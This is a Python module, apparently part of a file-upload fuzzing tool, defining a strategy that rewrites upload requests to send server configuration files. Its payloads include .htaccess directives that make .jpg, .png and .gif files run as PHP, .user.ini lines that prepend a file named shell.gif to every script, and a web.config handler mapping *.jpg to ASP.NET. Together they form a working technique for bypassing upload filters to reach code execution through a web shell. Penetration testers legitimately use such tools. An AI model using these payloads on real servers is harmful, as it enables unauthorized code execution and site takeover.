# -*- coding: utf-8 -*-
"""配置文件上传策略"""

from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts, safe_regex_search


class ConfigFileStrategy(FuzzStrategy):
    name = "config_files"
    description = "Configuration file upload techniques"
    category = "config_files"

    CONFIG_FILES = [
        '.htaccess',
        '.user.ini',
        'web.config',
        '.php.ini',
        'php.ini',
    ]

    CONFIG_CONTENTS = {
        '.htaccess': [
            'SetHandler application/x-httpd-php',
            'AddType application/x-httpd-php .jpg',
            'AddType application/x-httpd-php .png',
            'AddType application/x-httpd-php .gif',
            '<FilesMatch ".*">\nSetHandler application/x-httpd-php\n</FilesMatch>',
        ],
        '.user.ini': [
            'auto_prepend_file=shell.gif',
            'auto_prepend_file=1.gif',
            'auto_append_file=shell.gif',
        ],
        'web.config': [
            '<?xml version="1.0" encoding="UTF-8"?>\n<configuration>\n<system.webServer>\n<handlers>\n<add name="aspx" path="*.jpg" verb="*" type="System.Web.UI.PageHandlerFactory" />\n</handlers>\n</system.webServer>\n</configuration>',
        ],
    }

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        content_match = safe_regex_search(
            r'(Content-Type:[^\r\n]*(?:\r\n|\n){2})(.*?)(?:\r\n--|\n--|\Z)',
            template,
            default=None
        )

        for config_file in self.CONFIG_FILES:
            yield self._replace_filename(template, filename_match, config_file)

            if content_match and config_file in self.CONFIG_CONTENTS:
                content_header = content_match.group(1)
                original_content = content_match.group(2)

                modified = self._replace_filename(template, filename_match, config_file)

                for config_content in self.CONFIG_CONTENTS[config_file]:
                    if original_content:
                        payload = modified.replace(original_content, config_content)
                    else:
                        payload = modified.replace(content_header, content_header + config_content)
                    yield payload
